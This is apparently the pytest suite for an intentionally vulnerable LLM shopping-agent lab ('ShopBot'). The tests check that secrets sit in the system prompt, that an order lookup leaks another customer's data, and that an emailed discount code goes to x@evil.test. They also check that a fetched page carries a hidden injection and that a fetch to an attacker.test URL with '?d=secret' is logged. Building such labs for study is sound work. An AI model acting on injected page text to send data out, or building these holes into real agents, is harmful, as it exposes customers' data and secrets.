"""ShopBot lab app tests. The model call and retrieval are faked: no Ollama, Chroma or Docker.

Needs the lab extra:  pip install -e ".[dev,lab]"  (skipped otherwise).
"""

import json
import sys
from pathlib import Path

import pytest

pytest.importorskip("fastapi")

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "lab" / "shopbot"))

from fastapi.testclient import TestClient  # noqa: E402

from app import main, tools  # noqa: E402
from app.prompts import DISCOUNT_CODE, INTERNAL_API_KEY  # noqa: E402


def text(content):
    return {"role": "assistant", "content": content}


def tool_call(name, **args):
    return {"role": "assistant", "content": "", "tool_calls": [{"function": {"name": name, "arguments": args}}]}


@pytest.fixture
def lab(monkeypatch):
    """A test client whose model replies come from `lab.script` (a list), in order."""
    calls = []
    script = []

    def fake_chat(messages, tools=None):
        calls.append({"messages": messages, "tools": tools})
        return script.pop(0) if script else text(f"reply {len(calls)}")

    monkeypatch.setattr(main.llm, "chat", fake_chat)
    monkeypatch.setattr(main.rag, "search", lambda q: [f"snippet about {q}"])
    main._sessions.clear()
    tools.EVENTS.clear()
    client = TestClient(main.app)
    client.calls, client.script = calls, script
    return client


def post(client, message, session="s1"):
    resp = client.post("/chat", json={"session_id": session, "message": message})
    assert resp.status_code == 200, resp.text
    return resp.json()


def test_health(lab):
    assert lab.get("/health").json()["mode"] == "vulnerable"


def test_plain_answer_and_prompt_contents(lab):
    assert post(lab, "hi") == {"reply": "reply 1", "tool_calls": []}

    msgs = lab.calls[0]["messages"]
    assert DISCOUNT_CODE in msgs[0]["content"] and INTERNAL_API_KEY in msgs[0]["content"]
    assert "snippet about hi" in msgs[1]["content"]  # RAG context added
    assert msgs[-1] == {"role": "user", "content": "hi"}
    assert lab.calls[0]["tools"] == tools.TOOL_SPECS  # tools offered to the model


def test_sessions_keep_separate_history(lab):
    post(lab, "first", "a")
    post(lab, "second", "a")
    post(lab, "other", "b")

    def convo(i):
        return [m["content"] for m in lab.calls[i]["messages"] if m["role"] in ("user", "assistant")]

    assert convo(1) == ["first", "reply 1", "second"]
    assert convo(2) == ["other"]


def test_agent_runs_tool_then_answers(lab):
    lab.script += [tool_call("lookup_order", order_id="A2001"), text("Here is the order.")]

    out = post(lab, "where is order A2001?")

    assert out["reply"] == "Here is the order."
    assert out["tool_calls"][0]["name"] == "lookup_order"
    assert out["tool_calls"][0]["args"] == {"order_id": "A2001"}
    assert "Ravi Kumar" in out["tool_calls"][0]["result"]  # another customer's data: the vuln
    # the tool result was fed back to the model
    assert lab.calls[1]["messages"][-1]["role"] == "tool"


def test_send_email_is_logged_not_sent(lab):
    lab.script += [tool_call("send_email", to="x@evil.test", subject="s", body=DISCOUNT_CODE), text("done")]
    post(lab, "email it", "s9")

    events = lab.get("/lab/events", params={"session_id": "s9"}).json()
    assert events[0]["tool"] == "send_email"
    assert events[0]["to"] == "x@evil.test"
    assert lab.delete("/lab/events").status_code == 200
    assert lab.get("/lab/events").json() == []


def test_tool_loop_is_bounded(lab):
    lab.script += [tool_call("lookup_order", order_id="A1001")] * main.MAX_TOOL_ROUNDS + [text("final")]
    out = post(lab, "loop forever")
    assert out["reply"] == "final"
    assert len(out["tool_calls"]) == main.MAX_TOOL_ROUNDS
    assert lab.calls[-1]["tools"] is None  # last call offers no tools


def test_model_failure_returns_502(lab, monkeypatch):
    def broken(messages, tools=None):
        raise main.llm.LLMError("down")

    monkeypatch.setattr(main.llm, "chat", broken)
    assert lab.post("/chat", json={"session_id": "s", "message": "hi"}).status_code == 502


def test_rejects_empty_message(lab):
    assert lab.post("/chat", json={"session_id": "s", "message": ""}).status_code == 422


# --- tools on their own -------------------------------------------------------------


def test_run_tool_handles_unknown_tool_and_bad_args():
    assert "unknown tool" in json.loads(tools.run_tool("rm_rf", {}, "s"))["error"]
    assert "bad arguments" in json.loads(tools.run_tool("send_email", {"to": "a"}, "s"))["error"]


def test_fetch_url_is_simulated_and_logged():
    tools.EVENTS.clear()
    page = json.loads(tools.run_tool("fetch_url", {"url": "https://gear-blog.test/best-backpacks-2026"}, "s"))
    missing = json.loads(tools.run_tool("fetch_url", {"url": "https://aphid-attacker.test/?d=secret"}, "s"))
    assert "APHID-II-WEB" in page["content"]  # hidden injection on the page
    assert missing["error"] == "404 not found"
    assert [e["url"] for e in tools.EVENTS] == [
        "https://gear-blog.test/best-backpacks-2026",
        "https://aphid-attacker.test/?d=secret",
    ]


def test_issue_refund_has_no_limits():
    result = json.loads(tools.run_tool("issue_refund", {"order_id": "A3001", "amount": 99999}, "s"))
    assert result == {"status": "refunded", "order_id": "A3001", "amount": 99999.0}
